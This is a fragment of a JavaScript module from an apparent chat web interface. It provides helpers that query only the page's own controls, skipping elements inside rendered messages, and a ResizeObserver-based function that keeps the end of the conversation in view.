     * The elements matching the selector that belong to the page itself, never to a rendered message. A script that
     * reads the page's own controls (settings, tool checkboxes, prompt templates) must use this rather than
     * document.querySelectorAll, or an answer that wrote a look-alike control would be read as one of the page's.
     */
    function queryPageElements(selector, scope) {
        const root = scope || document;

        return Array.prototype.filter.call(root.querySelectorAll(selector), function (element) {
            return !isInsideRenderedMessage(element);
        });
    }

    // The first element matching the selector that belongs to the page itself, or null.
    function queryPageElement(selector, scope) {
        return queryPageElements(selector, scope)[0] || null;
    }

    /*
     * Keeps the end of a conversation in view when its messages get less room, such as when the message box grows. A user
     * who scrolled up is not moved.
     */
    function keepEndInView(container) {
        if (!window.ResizeObserver) {
            return;
        }

        let height = container.clientHeight;

        new ResizeObserver(function () {
            const wasAtEnd = container.scrollHeight - height - container.scrollTop <= 30;

            height = container.clientHeight;

            if (wasAtEnd) {
                container.scrollTop = container.scrollHeight;
            }
        }).observe(container);
    }

    return {
        keepEndInView: keepEndInView,
        registerRoot: registerRoot,
        isInsideRenderedMessage: isInsideRenderedMessage,
        queryPageElements: queryPageElements,
        queryPageElement: queryPageElement
    };
})();
